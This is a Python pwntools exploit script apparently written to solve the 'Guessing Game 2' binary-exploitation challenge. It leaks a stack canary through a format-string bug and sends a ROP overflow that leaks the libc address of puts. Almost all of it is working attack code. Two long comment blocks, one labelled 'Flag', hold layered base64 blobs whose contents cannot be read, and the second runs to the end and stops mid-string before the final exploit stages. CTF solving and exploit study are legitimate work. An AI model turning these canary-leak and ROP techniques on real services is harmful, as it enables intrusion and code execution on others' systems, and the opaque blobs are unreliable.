
#!/usr/bin/env python3
"""
Verbose exploit for CyLab Academy Guessing Game 2.

Usage:
    python3 solve.py HOST PORT
    python3 solve.py HOST PORT PATH_TO_LIBC
    python3 solve.py HOST PORT --brute-force

Place this script beside vuln and libc.so.6, or provide their paths.
"""

from __future__ import annotations

import argparse
import re
import sys
from pathlib import Path

from pwn import ELF, context, log, p32, remote, u32

context.clear(arch="i386", os="linux")
context.log_level = "error"

HERE = Path(__file__).resolve().parent
DEFAULT_BINARY = HERE / "vuln"
DEFAULT_LIBC = HERE / "libc.so.6"

PROMPT = b"What number would you like to guess?\n"
NAME_PROMPT = b"Name? "
CONGRATS_PROMPT = b"Congrats: "
NOPE = b"Nope!\n\n"

# Confirmed from the challenge binary.
BUFFER_TO_CANARY = 512
BUFFER_TO_RET = 528
CANARY_FORMAT_INDEX = 135

# Confirmed winning answer for the remote challenge.
DEFAULT_GUESS = -2623


# ------------------------------------------------------------
# Verbose IO
# ------------------------------------------------------------

def show_io(direction: str, data: bytes) -> None:
    """Display the exact bytes exchanged with the server."""

    print(f"\n{'=' * 18} {direction} ({len(data)} bytes) {'=' * 18}")

    print("repr:", repr(data))

    if data:
        print("hex: ", data.hex(" "))

        # Display readable text as well.
        printable = data.decode("latin-1", errors="replace")
        print("text:")
        print(printable, end="" if printable.endswith("\n") else "\n")

    print("=" * 60, flush=True)


def send(io, data: bytes, description: str = "") -> None:
    if description:
        print(f"\n[CLIENT] {description}", flush=True)

    show_io("SEND", data)
    io.send(data)


def sendline(io, data: bytes, description: str = "") -> None:
    if description:
        print(f"\n[CLIENT] {description}", flush=True)

    show_io("SEND", data + b"\n")
    io.sendline(data)


def recvuntil(io, delimiter, description: str = "", timeout: int = 8) -> bytes:
    if description:
        print(f"\n[SERVER] Waiting for: {description}", flush=True)

    data = io.recvuntil(delimiter, timeout=timeout)

    if not data:
        raise RuntimeError(
            f"Timeout waiting for {description or delimiter!r}"
        )

    show_io("RECV", data)
    return data


def recvline(io, description: str = "", timeout: int = 8) -> bytes:
    if description:
        print(f"\n[SERVER] {description}", flush=True)

    data = io.recvline(timeout=timeout)

    if not data:
        raise RuntimeError(
            f"Timeout waiting for line: {description}"
        )

    show_io("RECV", data)
    return data


def recvn(io, count: int, description: str = "", timeout: int = 8) -> bytes:
    if description:
        print(f"\n[SERVER] {description}", flush=True)

    data = io.recvn(count, timeout=timeout)

    if len(data) != count:
        show_io("INCOMPLETE RECV", data)
        raise RuntimeError(
            f"Expected {count} bytes, received {len(data)}"
        )

    show_io("RECV", data)
    return data


def sendlineafter(
    io,
    delimiter: bytes,
    data: bytes,
    description: str = "",
) -> None:
    recvuntil(
        io,
        delimiter,
        f"Waiting for input prompt ({delimiter!r})",
    )
    sendline(io, data, description)


# ------------------------------------------------------------
# Guessing game
# ------------------------------------------------------------

def find_winning_guess(io, guess: int, brute_force: bool = False) -> int:
    """
    Submit the confirmed guess.

    If --brute-force is enabled, scan the remaining possible signed
    remainder values if the initial guess is rejected.
    """

    candidates = [guess]

    if brute_force:
        candidates.extend(
            n for n in range(-4094, 2)
            if n != 0 and n != guess
        )

    for candidate in candidates:
        sendlineafter(
            io,
            PROMPT,
            str(candidate).encode(),
            f"Submit guessing-game answer: {candidate}",
        )

        result = recvuntil(
            io,
            (NOPE, NAME_PROMPT),
            "Waiting for either rejection or the name prompt",
        )

        if result.endswith(NAME_PROMPT):
            log.success(f"Winning guess: {candidate}")
            return candidate

        if result.endswith(NOPE):
            log.warning(f"Guess {candidate} was rejected")

            if not brute_force:
                raise RuntimeError(
                    f"Guess {candidate} was rejected. "
                    "Try --brute-force or verify the challenge instance."
                )

            continue

        raise RuntimeError(
            f"Unexpected guessing-game response: {result!r}"
        )

    raise RuntimeError("No winning guess found")

#Flag : Vm0wd2QyVkhVWGhUV0docFVtMW9WRll3Wkc5V01WbDNXa1JTVjFKdGVGWlZNbmhQWVd4YWMxZHVjRmhoTWsweFZqQmFTMlJIVmtWUmJVWlhWbXhzTTFkV1pIcGxSbGw1VTJ0V1ZXSklRbGhXYlRWRFZWWmFjbHBJY0d4U2JHdzBWa2MxVDFsV1NuVlJiR2hYWWxob00xWldXbHBsUm1SMFpFWlNUbFp1UWpWV1IzaGhZekpHUjFOdVRtcFNiV2hvVm1wT2IyRkdjRmRYYlVacVZtdHdNRnBGV210VWJVWTJVbFJDVjJFeVRYaFZha1pXWlZaT2NtRkhhRk5sYlhoWFZtMHdlRlV3TlhOalJscFlZbGhTV0ZSV1dtRmxWbkJHVjJ4a1ZXSlZXVEpXYlhoelZqRmFObEZZYUZkaGExcDZWbXBHVDJSV1ZuUmxSbEpUVmtaYWIxWnRNVEJXTVd4WVZtNU9WbUpHV2xSWmEyaERZMnhTV0dSSFJsUmlSMUo1VmpJeFIyRkdXbk5qU0hCYVRVWktXRlpxUmt0U2JHUnpZVVp3YUdFeGNHaFhiRlpoWVRKT2MxcElUbWhTTW1oeldXeG9iMWRXV1hoWGJYUk9VbXRzTTFSVmFHOWhiRXAwVld4c1dtSkhhRlJXTVZwWFkxWkdWVkpzVGs1V00xRjZWakowVTFVeVJrZFRXR2hZWW0xNFdGUlhOVU5XUmxweFUydGFiRkl3TlVoV1YzaHJWakZLVjJOR1VsaGlSbHBvV1ZSS1QyTXhjRWxUYkVKWFlYcFdWVmRYZEc5Uk1WcFhWMjVLV0dKWVFuTlZiWGhMWlZaU2MxZHRkRmROYTFZMVZsZDRVMVl5UlhsVlZFSlhWak5vYUZacVJsZFhWbkJIVVd4YVYxSkZSVEU9

# ------------------------------------------------------------
# Canary leak
# ------------------------------------------------------------

def leak_canary(io) -> int:
    """
    Leak the stack canary through the printf(name) format-string bug.
    """

    print("\n========== CANARY LEAK ==========", flush=True)

    probe = b"AAAA.%7$p.%135$p"

    sendline(
        io,
        probe,
        "Send format-string probe to leak stack canary",
    )

    line = recvline(
        io,
        "Read format-string output",
    )

    match = re.search(
        rb"AAAA\.(0x[0-9a-fA-F]+)\.(0x[0-9a-fA-F]+)",
        line,
    )

    if not match:
        raise RuntimeError(
            f"Could not parse format-string response: {line!r}"
        )

    marker = int(match.group(1), 16)
    canary = int(match.group(2), 16)

    if marker != 0x41414141:
        raise RuntimeError(
            f"Format-string position mismatch: {hex(marker)}"
        )

    if (canary & 0xff) != 0:
        raise RuntimeError(
            f"Invalid canary value: {hex(canary)}"
        )

    log.success(f"Stack canary: {hex(canary)}")

    # Consume the blank lines and next guessing prompt.
    recvuntil(
        io,
        PROMPT,
        "Wait for main() to return to the guessing loop",
    )

    return canary


# ------------------------------------------------------------
# ROP payload construction
# ------------------------------------------------------------

def make_overflow(canary: int, return_chain: list[int]) -> bytes:
    payload = b"A" * BUFFER_TO_CANARY
    payload += p32(canary)

    # Padding between canary and saved EIP.
    payload = payload.ljust(BUFFER_TO_RET, b"B")

    payload += b"".join(
        p32(address) for address in return_chain
    )

    # gets() terminates on newline.
    if b"\n" in payload:
        raise RuntimeError(
            "ROP payload contains a newline byte. "
            "Reconnect and try again."
        )

    return payload


# ------------------------------------------------------------
# Leak puts() address
# ------------------------------------------------------------

def leak_puts(io, guess: int, canary: int, elf: ELF) -> int:
    print("\n========== LIBC LEAK ==========", flush=True)

    puts_plt = int(elf.plt["puts"])
    puts_got = int(elf.got["puts"])
    win_addr = int(elf.symbols["win"])

    log.info(f"puts@PLT = {hex(puts_plt)}")
    log.info(f"puts@GOT = {hex(puts_got)}")
    log.info(f"win()    = {hex(win_addr)}")

    # The canary leak already consumed the next guessing prompt.
    sendline(
        io,
        str(guess).encode(),
        "Trigger win() again for the first buffer overflow",
    )

    recvuntil(
        io,
        NAME_PROMPT,
        "Wait for the next name prompt",
    )

    # puts(puts@GOT), then return to win().
    chain = [
        puts_plt,
        win_addr,
        puts_got,
    ]

    payload = make_overflow(canary, chain)

    sendline(
        io,
        payload,
        "Send first ROP payload: leak puts@GOT",
    )

    recvuntil(
        io,
        CONGRATS_PROMPT,
        "Read win() output prefix",
    )

    # printf(winner) prints the buffer, followed by newline.
    recvline(io, "Read printed winner buffer")
    recvline(io, "Read additional newline")

    # puts(puts@GOT) prints the resolved pointer.
    raw = recvn(
        io,
        4,
        "Read four bytes of the puts() pointer",
    )

    puts_addr = u32(raw)

    log.success(f"Remote puts(): {hex(puts_addr)}")

    # Do not consume NAME_PROMPT here.
    # The stage-two sendlineafter() will consume it.

    return puts_addr

#Vm0wd2QyUXlVWGxWV0d4V1YwZDRWMVl3WkRSV01WbDNXa1JTVjAxV2JETlhhMUpUVmpBeFYySkVUbGhoTVVwVVZtcEJlRll5U2tWVWJHaG9UVlZ3VlZadGNFSmxSbGw1VTJ0V1ZXSkhhRzlVVmxaM1ZsWmFjVkZ0UmxSTmJFcEpWbTEwYTFkSFNrZGpSVGxhVmpOU1IxcFZXbUZrUjA1R1UyMTRVMkpIZHpGV1ZFb3dWakZhV0ZOcmFHaFNlbXhXVm1wT1QwMHhjRlpYYlVaclVqQTFSMWRyV25kV01ERkZVbFJHVjFaRmIzZFdha1poVjBaT2NtRkhhRk5sYlhoWFZtMXdUMVF3TUhoalJscFlZbGhTV0ZSV2FFTlNiRnBZWlVaT1ZXSlZXVEpWYkZKRFZqQXhkVlZ1V2xaaGExcFlXa1ZhVDJOc2NFZGhSMnhUVFcxb2IxWXhaREJaVmxsM1RVaG9hbEpzY0ZsWmJGWmhZMnhXY1ZGVVJsTk5WMUo1VmpKNFQxWlhTbFpYVkVwV1lrWktTRlpxUm1GU2JVbDZXa1prYUdFeGNHOVdha0poVkRKT2RGSnJhR2hTYXpWeldXeG9iMWRHV25STldHUlZUVlpHTTFSVmFHOWhiRXB6WTBac1dtSkdXbWhaTW5oWFkxWkdWVkpzVGs1V2JGa3hWa1phVTFVeFduSk5XRXBxVWxkNGFGVXdhRU5UUmxweFVtMUdVMkpWYkRaWGExcHJZVWRGZUdOSE9WZGhhMHBvVmtSS1QyUkdTbkpoUjJoVFlYcFdlbGRYZUc5aU1XUkhWMjVTVGxOSGFGQlZiVEUwVmpGU1ZtRkhPVmhTTUhCNVZHeGFjMWR0U2tkWGJXaGFUVzVvV0ZreFdrZFdWa3B6VkdzMVYwMVZiekZXYlhCTFRrWlJlRmRzYUZSaVJuQnhWV3hrVTFsV1VsWlhiVVpPVFZad2VGVXlkREJXTVZweVkwWndXR0V4Y0ROV2FrWkxWakpPU1dKR1pGZFNWWEJ2Vm10U1MxUXlUWGxVYTFwb1VqTkNWRmxZY0ZkWFZscFlZMFU1YVUxcmJEUldNV2h2V1ZaS1IxTnNaRlZXYkZwNlZHeGFZVmRGTlZaUFZtaFRUVWhDU2xac1pEUmpNV1IwVTJ0b2FGSnNTbGhVVlZwM1ZrWmFjVk5yWkZOaVJrcDZWa2N4YzFVeVNuSlRiVVpYVFc1b1dGbHFTa1psUm1SWldrVTFWMVpzY0ZWWFZsSkhaREZaZUdKSVNsaGhNMUpVVlcxNGQyVkdWbGRoUnpsb1RWWndlbFl5Y0VkV01ERjFZVWhLV2xaWFVrZGFWM2hIWTIxS1IyRkdhRlJTVlhCS1ZtMTBVMU14VlhoWFdHaFlZbXhhVjFsc1pHOVdSbXhaWTBaa2JHSkhVbGxhVldNMVlWVXhXRlZyYUZkTmFsWlVWa2Q0YTFOR1ZuTlhiRlpYWWtoQ1NWWkdVa2RWTVZwMFVtdG9VRll5YUhCVmJHaERUbXhrVlZGdFJtcE5WMUl3VlRKMGExZEhTbGhoUjBaVlZteHdNMWxWV25kU2JIQkhWR3hTVTJFelFqVldSM2hoVkRKR1YxTnVVbEJXUlRWWVZGYzFiMWRHWkZkWGJFcHNVbTFTZWxsVldsTmhWa3AxVVc1b1YxWXphSEpXVkVaelZqRldjMWRzYUdsV1ZuQlFWa1phWVdReVZrZFdXR3hyVWtWS1dGUldXbmRsVm10M1YyNWtXRkl3VmpSWk1HaExWMnhhV0ZWclpHRldWMUpRVldwS1MxSXlSa2hoUlRWWFltdEtNbFp0TVRCVk1VMTRWVzVTVjJFeVVuRlZiR1EwVm14c2MxcEhPVmRTYkVwWlZHeGpOVll4V25OalJXaFlWa1UxZGxsV1ZYaFhSbFoxWTBaa1RsWXlhREpXTVZwaFV6RkplRlJ1VmxKaVJscFlWRlJHUzA1c1draGxSMFphVmpGS1IxUnNXbUZWUmxwMFZXNUNWMkpIYUVSVk1WcGhZMVpPY1ZWc1drNVdNVWwzVmxSS01HSXlSa2RUYms1VVlrZG9WbFpzV25kTk1WcHlWMjFHYWxack5YbFhhMXBQWVZaS2NtTkVXbGRpUjA0MFdYcEdWbVF3TVVsaFJrNW9Za2hDV1ZkV1pEQmtiVkY0VjJ4V1UySkdjSE5WYlRGVFRWWlZlV042UmxoU2EzQmFWVmMxYjFZeFdYcGhTRXBWWVRKU1NGVnFSbUZYVm5CSVlVWk9WMVpHV2xkV2JHTjRUa2RSZVZaclpGZGliRXBQVm14a1UxWXhVbGhrU0dSWFRWZDRlVlpYTVVkWFJrbDNWbXBTV2sxSGFFeFdNbmhoVjBaV2NscEhSbGRXTVVwUlZsUkNWazVXV1hoalJXaG9VakpvVDFVd1ZrdE5iRnAwVFZSQ1ZrMVZNVFJXVm1oelZtMUZlVlZzV2xwaVdGSXpXVlZhVjJSSFZrWmtSM0JUWWtoQ05GWnJZM2RPVmxsNFYyNU9hbEpYYUZsV2ExVXhaR3hzVjFaWWFGaFNiRm94V1RCYWExUnNXWGxoUkVwWFRWWndhRlY2UmtwbFJsSjFWRzFHVTJKR2NGbFhWM1J2VVRBMWMxZHJhR3RTTUZwWVdXeGFZVmRXV2xoa1J6bG9UVlZ3TUZsVldsTldWbHBZWVVWU1ZrMXVhR2haZWtaM1VsWldkR05GTlZkTlZXd3pWbXhTUzAxSFJYaGFSV2hVWWtkb2IxVnFRbUZXYkZwMFpVaGtUazFZUWxsYVZXaExZa1phVlZKc1pGaGhNWEJRV1ZaYVMyTnRUa1ZYYkdScFVqQTBNRmRZY0VkV2JWRjNUVlZzYUZKck5XOVphMmhEVjFaa1YxcEVRbXRpVmtZMFZqSjRWMVV5U2tkalNFNVdZbFJHVkZSV1dsWmxWMDQyVW14b1UyRXpRbUZXVm1NeFlqRlplRmRZY0doVFJYQldXVlJLVTFOR1ZuRlNiVVpZVm01Q1NWbFZXazlXTVZwSFYyeGFWMkpIVGpSVWEyUlNaVlphY2xwR1pGaFNNMmg1Vmxkd1ExbFhUa2RXYmxKc1UwZFNjMWxyV2xkT1ZuQldZVWQwV0ZJd2NFaFpNRnB2VjJzeFNHRkZlRmRoYTFwb1ZXMTRhMk50VmtkYVIyaG9UVEJLVWxac1pEUlpWMFY1VkZob2FsSlhhSEJWYlRGdlZrWmFjMkZGVGxSTlZuQXdWRlpTUTFack1WWk5WRkpYWWtkb2RsWXdXbXRUUjBaSVlVWmFUbEp1UW05V2JURTBZekpPYzFwSVNtdFNNMEpVV1d0b1EwNUdXbkpaTTJSUFZteHNORll5TlU5aGJFcFlZVVpzVjJFeFZYaGFSM2h6VmpGYVdXRkdhRk5pUm05NFYxUkNZV0V4VW5OWFdHeG9Va1Z3V0ZSV1duZGhSbFkyVW10d2JGSnNTakZXYlhoTFlWWktjMk5HYkZkU2JFcElWWHBCTVdNeFpISmFSbHBvVFd4S1dGWkdXbUZrTURGSFZtNVNhMUo2YkZkVmJYaDNUVVpzVmxkc1RsZFdiSEJaV1ZWV1UxWnJNWFZoUjJoYVpXdGFNMVZzV2xka1IwNUdUbFprVGxaWGQzcFdiWGhyVGtkSmVWUlliRk5oTWxKVldXdGtVMVpXYkhOV2JVWm9VbXh3ZUZaSGVFOWhSa3B6WWtST1YwMXFWbkpXVkVwTFVqSk9SMk5HY0ZkV2JrSjVWbXRrTkZsWFRuUlVhMVpYWWtkU1ZGUlVTbTlpTVZweVZXdDBVMDFYVWtoVk1uaHpXVlpKZWxGc1VsZGhhelYyVmpGYWExZEhWa2hQVmtwT1ZtdHdTVlpzWXpGVE1XUklVMnRhYWxORk5WZFpiRkpIVmtad1dHVklUbGRpUjFKNlZrY3hiMVV4V2taWGFscFhWa1ZyZUZscVJscGxSbVJaWTBaYWFWSXlhRnBXYlRFMFpERnNWMk5HV2xoaVdGSnlWbTEwZDJWc1duUk5WemxWWWtWd1NGWXlNVWRXTWtwSVZHcFNWV0V5VWxOYVZscGhZMnh3UjFwSGJHbFNXRUkxVm14U1EyRXhWWGxVYTJSWFltdGFVMWx0TVZOWFJsSlhWMjVPVDFadVFrZFpWVlUxVjBaSmQyTkZhRnBOUm5CMlZqSnplRkl4VG5OUmJHUk9ZV3RhU0Zkc1dtRldNazV6WTBWb1UySkhVazlVVnpGdlUyeFplRlZyY0d4U2F6RTBWVEZvYjJGc1NsaFZiV2hXWWtaS1dGWkVSbGRqTWtaR1ZHeFNUbFp1UVhkV1JscFRVVEZhY2sxV1drNVdSa3BZV1d0a2IyUnNXWGRYYlhSVVVqQmFTRmxWV25kaFZtUklZVWM1VjJKWVFraFpla3BPWlZaS2NsZHNWbWxTTVVwVlYxZDRiMkl4YkZkYVJsWlNZbFZhYjFSWGRGZE5NVkpYVjIxMGFHSkZjRWRWTWpGSFZsWmFWMk5IUm1GU1JWcDZWbXBHWVZkWFJraGpSVFZYVmtaV05GWXhVa05aVjBWNFZXNVNVMkpyTlZsWmExcGhWMFpzVlZOc1NrNVNiWGhXVlcxek5WVXdNVmRqUkVaWFVqTm9kbGxXV2t0ak1rNUhZa1prVTJKRmNFbFdXSEJDVFZkTmVGcElTbWhTTTJoVVZGVmFkMWRXV2tkYVJGSlVUVlUxV0ZZeWVHOWhNVW8yWWtjNVZWWnNXbnBVYkZwelZtMUdSbFJzWkdsV1dFSktWMVpXVjFReGJGZFRhMXBZWWxkb1lWcFhkR0ZOTVZaelYyeGthMUl3TlVkVWJGcHJWR3hhV0dRemNGZGlXR2hVVlhwQmVGTkdTbGxoUjBaVFZqSm9WbGRYZEd0aU1rbDRWbTVHVW1KVldsaFphMXAzVFVad1ZtRkhkRlZoZWtaWldsVmFhMVl3TVhGV2JrcFhWa1Z3VEZVeFdrZGpiVVpIV2taT1RrMXRhRlpXYlRGM1V6Rk5lVlJ1VGxWaWEzQnZWVzB4VTFaR1VsVlRiVGxwVFZad2VWWlhkREJWTURGWVZXdG9WazF1YUhwWFZscEtaV3hHYzFWc1pHaGhlbFl5Vm1wR1lXRXhaRWhXYTJoUVZtdHdUMVpzVWtaTlJtUlZVVzFHV2xac2JEUlhhMVp2WVVaS2MxTnNXbGRpVkVaVVZtdGFkMWRIVmtsVWJHUnBVakZLTmxaclkzaGlNVmw1VWxod1VsZEhhRmhXYlRGU1RVWndSVkpzY0d4V2F6VjZXV3RhWVdGV1NYbGhSemxYVmpOU1dGZFdXbk5XTWs1SFYyMUdVMWRHU2xaV2JURjZUVmRXYzJKR1dtRlNlbXhXV1Zod1IxWXhhM2RYYlVaWFRXdHdTVlpIY0ZOV1YwVjVWV3hPWVZac2NHaFpNbmgzVWpGd1IyRkdUazVOYldjeFZtMTRhMlF4UlhoaVJtaFZZVEpTV0ZsdGVFdGpNVlYzV2taT2FrMVhlSGxXTW5oclZERmFkVkZzWkZwV1YxRjNWakJhU21ReVRrWmhSbkJPVW01Q01sWnFTbnBsUms1SFZtNVdXR0pIVWs5WmJURnZZakZhY1ZGdFJsZE5helY2V1RCV2IxVXlTa2hWYkdoVlZteGFNMVpYZUdGak1YQkpXa1pTVGxaWGR6QldWRVp2WXpGVmVWSlliR2hUUlVwWFdXeG9UbVZHYTNkWGJrNVhWbXRhTVZkclZURmhWa3AxVVZoa1YxSnNjRlJWVkVaaFkyc3hWMWRyTlZkU2EzQlpWbTB3ZUdJeVZuTlhibEpPVmxad2MxWnRlR0ZsYkZwMFpVaGthRlp0VWtoVk1XaDNWMFpaZWxGcmFGZGhhM0JRVm1wR1UyUldWbk5SYkdScFZtdHdWbFl4WkRSaU1rbDRZa1prWVZKc1dsTlpiRlpoWWpGU1dHUklaRlJXYkZZMVdrVmpOVll5U2xaalJXeGhWbGRTZGxacVNrdFRSbFp5VDFaV1YySklRalpXYlhCSFdWWmtXRkpyWkdoU2F6VndWVzAxUWsxV1dYaFhiR1JhVmpCV05GWlhOVk5WTWtweVRsWnNXbUV4Y0doV01GcHpWbFpPYzFOck5WTmlTRUpIVmxjeGVrNVdWWGROVm1ScVVrVmFXRmxzYUc5WFJteFhWMnQwYTFacldqRlhhMXByWVVkRmQyTkliRmhXTTBKSVdWUkdXbVZHY0VsVGJVWlRZa2hDZGxaR1pEUlRNV1JIVjJ0a1lWTklRbk5WYkZKWFYwWmFkRTVXVG1oTlZXd3pWako0YTFadFNsbGhTSEJWWWtad2VsWnRNVWRTYkZKeldrZHNWMWRGU2t0V01WcFhWakZWZUZkc2FGUmlSM2h2VlRCV2QxZEdiSEpYYm1SVVVtNUNSMVl5ZERCaE1VbDNUbFZrVldKR2NISldSM2hoVjBkUmVtTkdaR2xYUjJoVlZsaHdRbVZHVGtkVWJHeHBVbXMxYjFSWGVFdFdiR1JZVFZod1RsWnNjRmhaYTJoTFdWWktObUpHYUZwaE1YQXpXbGQ0V21WVk5WaGtSbFpvWld0YVdWZFVRbTlqTVZsM1RWaEdVMkV5YUdGV2FrNXZZVVpyZVUxVk9WTldhMW93VlcxNFQxWXdNVlpYV0hCWFlsaG9WRlY2Umt0a1JscDFWR3hPYVZJemFHOVdWekI0WWpKT1IxWnVVbXhUUjFKd1ZGWmtVMWRHV2xoa1JFSldUVVJHV1ZaWGRHOVdhekYxWVVod1dGWnNjRXRhVjNoSFl6RldjMXBIYUdobGJGbDVWbTF3UjFsWFJYaGFSV2hYWVRKb1VWWnRkSGRVTVZwMFpFaGtWRlpzY0hwWFdIQkhWa1V4V0dWR2FGWk5ibWh5V1ZkNFQxSnJOVmRhUm5CcFVtdHdTVlp0ZEdGa01XUklWbXRzVldKSFVuQlZha1pMVG14YWNsa3phR2xOVm13MVZXeG9kMVZzWkVoaFJtaFhZbFJHVTFSVlduZFNWa3B6WTBkNFYyRjZWalpYVjNSaFdWZEdWMU5ZYkdoU2VteFlWbXBPVTFkR1pGZGFSVGxxVFZad01WVnRlRk5oUlRCNFUyeGFWMkpVUlRCVmVrRjRVakpLUjFkc2FHaGxiWGgzVmxkd1EyUXhaSE5pUmxwV1lsVmFXRlJWVWtkWFZscFhZVWQwV0ZKc2NEQldWM2hQV1ZaYWMyTkhhRnBOYm1nelZXcEdkMU5IU2toaVJrNVlVbFZ3VTFadE1IZGxSVFZJVWxob1YxZEhhRmxaYlhNeFZqRnNjbHBIT1dwaVJsWXpWMnRhVDFZeFNuTlRiR2hYVFdwV1VGWkVSbUZrVmtaeldrWndWMVl4UmpOV2FrSmhVMjFSZVZScldtaFNia0pQVlcwMVEwMXNXbkZUYm5Cc1VtczFTVlZ0ZEdGaVJrcDBWV3M1V21KVVJuWlpha1poWTFaR2RGSnNaRTVoZWxZMlYxUkNWMkl4VlhsVGEyaFdZa2RvVmxadGVHRk5NVnBZWlVkR2FrMVlRa1pXVjNoM1ZqQXhSMWRVUmxkaE1YQjJXV3BLUjJNeFRuTmhSMmhVVWxWd1dGZFhlRk5TTWxKelYyNUtXR0pWV25GVVYzUmhVakZhU0dWR1RsVmlSbkF4VlZab2ExWXhTbk5qUmxKV1ZrVmFhRmt5YzNoV01XUnlUbFprVTJFelFscFdNV1F3WVRKSmVWVnVUbGhYUjFKWldXeG9VMVpXVm5GUmJVWlVVbTE0ZVZZeU5XdGhSbHAwVld0c1dsWlhUVEZXYWtwTFYxWkdjbUZHY0d4aE0wSlFWMnhhWVZNeVRuUlNhMlJTWWtkU2NGWnRkSGRXYkZsNFdrUlNhVTFyYkROVWJGcHJWMGRLYzFOck9WWmhNVnBvV1dwR1UxWXhaSFZVYXpsVFlrZDNNVlpIZUZaT1YwWklVMnRhYWxKWFVsZFVWM0JIWkd4YWRFMVZkRlJTYkZwNlZsZDRZVlJzU25WUmJXaFlZa1p3Y2xacVJrcGxWbEp5WVVkMFUxWkdXblpXUmxKRFV6Rk9SMWR1VW14U00xSlFWV3BDVjA1R1dsaE9WazVXVFd0d2VWUnNXbk5YYlVWNFkwZG9WMDFHY0hwV2JGcFBZekZPY2s1V1RtbFdhM0JhVm0xd1MwMUZNVWhTYmtwT1ZtMVNWVmxYZEdGWFJsWjFZMFZrYTJKR2NGWlZNblF3VlRBeGNrNVZhRnBoTVhCMlZtcEJkMlZYUmtoUFZtUlhaV3RKTUZac1kzaFdNVWw0WTBWc1YySkZOWEJWYkZKWFpERmFkR1ZIUm10TmExcElWakkxVTJGc1NsaFZiRlpWVm14YWVsUnJXbUZYUlRWV1QxWm9VMDFJUWxoV2FrbzBZVEZhZEZOc2JHaFNSVFZXVm14YWQyRkdXWGRXVkVaWFlrWktlbGRyVlRGaFJUQjNVMnQwVjAxV2NGaFdha1pXWlVaa2RWTnJOVmRpVmtwNFZsZHdTMkl4YkZkVmJHUllZbTFTVjFWdE1UQk9SbGw1WlVkMGFHRjZSbGxXVnpWelZsZEtSMk5JU2xkU00yaG9WakJrVW1WdFRrZGFSMnhZVWpKb05WWnJaREJoTVU1MFZteGtWbUpIZUhCVmJYTXhZakZTV0dWRmRGZGlSMUpaV2tWa01GWnJNVmRqUm1oYVlUSm9VRlpxU2t0V2JHUnpZVVp3YUUxWVFYcFdSbHBoWTIxUmVGcElVbXRTTW1oUFdWUk9RMU5XWkZWUmJUbHFUVlpzTTFSV2FGZGhSa3BHVGxkR1YyRXhXa2hVYTFwYVpVWmtjbHBIY0dsV1ZuQkpWakowWVZReFVuSk5XRkpvVW14d1dGbHNhRzlXUmxZMlVtdDBhMUpzY0RGV1IzaFBZVmRGZUdOR2NGaFdNMUp5VmxSS1QxSXhXblZTYkVwWFVsVndVRlpYTUhoVk1XUnpZVE5rVjJKWVVsaFVWM1IzVjBaV2RHTkZPVmRXYkhCNldUQm9TMVl3TVVoVmEzaFhUVWRTV0ZVeFdsTmpNazVIV2taT1YySlVhekpXYlRGM1VqRnNXRkpZYUdGU1YyaFlXVlJLYjFWV1duUmtTR1JWVFZad2VsWlhkR0ZVYkVwMFZXeGFWbFo2UmtoV01uaGhaRVpXY21KR1dtbFNNbWQ2Vm14amVGTXlUbkpPVm1Sb1VtNUNjRlZxU205V1ZscEhWV3RrYTAxV2JEUlhhMmhUWVRGSmVsRnVRbFpoYTFwTFdrUkdZVkpXU25Sa1IyeE9WbTEzZWxaR1dsZGhNa1pHVFVoc2JGSnRhR0ZaYTFwTFVURndWbGR1VG1wV2EzQjZXVEJrTkZVeVNsZFRhbFpYWVd0dk1GWlVTa2RYUms1eVlrWkthVkl5YUZsWFYzaHZWVEZrUjFwR1pHRlNiVkp4VkZaa1UwMVdWblJsUlRsb1ZtdHNORlV5Tlc5V01VcHpZMGhLVjFaRmNGaFpla3BMVWpGa2RGSnNUbXhpV0doWVZqRmFiMlF4U1hoWFdHaG9UVEpTYUZWc1pGTlhSbEpZWkVoa1ZGWnNjRWxaTUZwUFZqRlpkMVpxVmxkV00yaFFWMVphWVdNeVRraGhSbkJPWW0xbmVsWlhjRWRrTVU1SVUydG9hVkpyTlZsVmJGWnlaVVphZEUxVVVtaE5SRVpJVmpGb2IxWldaRWhoUm14WFRVZFNkbFpxUm5OamJIQklUMWR3YVZKc1dYcFdNblJoVkRGWmVGZHVUbXBTUlVwb1ZteGtiMk5zV1hkWGJVWnFUVlUxTVZrd1duZFdNVmw0VW1wT1YyRnJTbWhWTWpGU1pWWlNjbGR0YUZOaWEwcFFWbGN3TVZFd01YTlhia1pVWW01Q2MxVnRkSE5PUmxwSVRsVTVWbUpWY0VsV1YzTTFWMjFLVlZKdVdscGhhMXBvV1RGYVIyUkdTbk5hUlRWb1pXeFpNbFl4VWtOV01rbDRWbGhzVkdFeWFGZFphMlJ2Vm14YWRHVkhSazVOVm5CWldsVmtSMkZyTVZkWGJteFhVbnBHZGxaSGVHRlhSMUkyVVd4a1YxSldjREpYV0hCSFZtMVdWMU5zYkdsU01taFZWV3hXZDFkR1pGaGxSemxWWWxaYVNGbFVUbXRYUjBwSFkwaEtWVlpzY0ROYVZscDNVbXhhVlZKdGFGZGhNMEY0Vmxaa2QxVXhXWGhYYWxwU1lXeEtWMWxYZEdGaFJtdDVZek5vVjAxWFVubFViRnByVlRKRmVsRnNjRmRpVkVJeldsVmtTbVZXV25WVWJHaHBZWHBXV2xkWGVHOVZNVnBYVm01R1VtSlZXbFZaYTFwaFRVWndWbHBGWkdoU2JIQjVXV3RTVTFadFNraGhTRXBYWVd0d1RGWnNXa3RXVmtaelkwZDRhRTB3U2xGV01uaFhZVEZSZUZOdVVsTmhNbEpUV1d0a1UyTkdXblJrU0dSWFlrWnNORmRyVWtOV01ERnpVbXBTV0dFeWFGQldNR1JHWlZaV2MySkdjR2xTTW1oRlZteFdZVmxYVGxkU2JsWmhVbXhLV0ZscldscE5WbVJ5Vm0xd1QxWnNiRFZWTW5oaFlXeEtXR1ZIYUZkaVIxSlVXa2Q0WVdOV1RuSmtSbEpUWWtad05WWkVSbUZXTVZsNVUydHNVbUZzY0ZoWmJHaERVMFprVjFkdGRGaFNhM0I1VjJ0a2IxVXlSalpXYm1SWFZucEJlRlZYYzNoak1XUlpZVVpvYVZJeFNtaFdiWEJEVmpBMVIxZHNhRTlXVkd4WlZXMHhVMU5XY0ZaWmVsWlhZbFZXTkZZeWNFOVdNREZIWTBod1YwMUhVbFJWYlRGVFUwZE9TR0pHVG1sU00xRXhWbTE0YW1ReVZrWk5WV1JZVjBkU1QxWnRNVk5qVmxaeVZtMUdWMDFXU2xsVWJHTTFWVEZLYzJOSWFGWk5ibEYzVm10YVlXTnNaSEZTYkdob1RWaENlVmRXVm10U2JWRjVWR3RvVUZadFVsbFZNRlpMVWtaYVIxZHRkRlZpVmxwSVd